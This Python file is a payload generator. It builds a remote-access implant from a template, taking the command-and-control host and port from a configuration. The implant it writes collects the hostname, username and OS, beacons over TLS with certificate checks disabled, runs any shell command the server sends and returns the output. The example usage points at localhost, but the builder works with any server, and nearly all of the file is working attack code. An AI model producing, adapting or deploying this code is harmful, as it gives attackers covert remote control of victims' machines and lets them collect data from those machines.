import base64
import random
import string

class PayloadGenerator:
    def __init__(self):
        self.templates = {}
    
    def generate_implant_code(self, config):
        """Generate implant code with custom configuration"""
        template = '''
import socket
import ssl
import json
import time
import random
import platform
import subprocess
import os

class DeployedImplant:
    def __init__(self):
        self.c2_host = "{c2_host}"
        self.c2_port = {c2_port}
        self.agent_id = self.generate_id()
        self.beacon_interval = {beacon_interval}
        self.jitter = 0.2
        
    def generate_id(self):
        hostname = platform.node()
        username = os.getenv('USERNAME', 'unknown')
        return f"{{hostname}}-{{username}}-{random_id}"
    
    def collect_system_info(self):
        return {{
            'agent_id': self.agent_id,
            'hostname': platform.node(),
            'os': platform.system(),
            'username': os.getenv('USERNAME', 'unknown'),
            'timestamp': time.time()
        }}
    
    def execute_command(self, command_data):
        try:
            cmd = command_data.get('cmd', '')
            if platform.system() == "Windows":
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
            else:
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
            
            return {{
                'success': True,
                'output': result.stdout,
                'error': result.stderr
            }}
        except Exception as e:
            return {{'success': False, 'error': str(e)}}
    
    def connect_to_c2(self):
        try:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            ssl_sock = context.wrap_socket(sock, server_hostname=self.c2_host)
            ssl_sock.connect((self.c2_host, self.c2_port))
            return ssl_sock
        except:
            return None
    
    def beacon(self):
        while True:
            try:
                sock = self.connect_to_c2()
                if sock:
                    system_info = self.collect_system_info()
                    sock.send(json.dumps(system_info).encode())
                    
                    while True:
                        data = sock.recv(4096)
                        if not data:
                            break
                        command = json.loads(data.decode())
                        result = self.execute_command(command)
                        sock.send(json.dumps(result).encode())
                    
                    sock.close()
            except Exception as e:
                pass
            
            sleep_time = self.beacon_interval * (1 + random.uniform(-self.jitter, self.jitter))
            time.sleep(sleep_time)

if __name__ == "__main__":
    implant = DeployedImplant()
    implant.beacon()
'''
        
        # Replace placeholders
        implant_code = template.format(
            c2_host=config['c2_host'],
            c2_port=config['c2_port'],
            beacon_interval=config.get('beacon_interval', 30),
            random_id=''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
        )
        
        return implant_code
    
    def save_payload(self, payload, filename):
        """Save payload to file"""
        with open(filename, 'w') as f:
            f.write(payload)
        print(f"[+] Payload saved as: {filename}")
        return filename

# Example usage
if __name__ == "__main__":
    generator = PayloadGenerator()
    
    config = {
        'c2_host': 'localhost',
        'c2_port': 8443,
        'beacon_interval': 10
    }
    
    # Generate implant
    implant_code = generator.generate_implant_code(config)
    generator.save_payload(implant_code, "generated_implant.py")
    print("[+] Implant generated successfully!")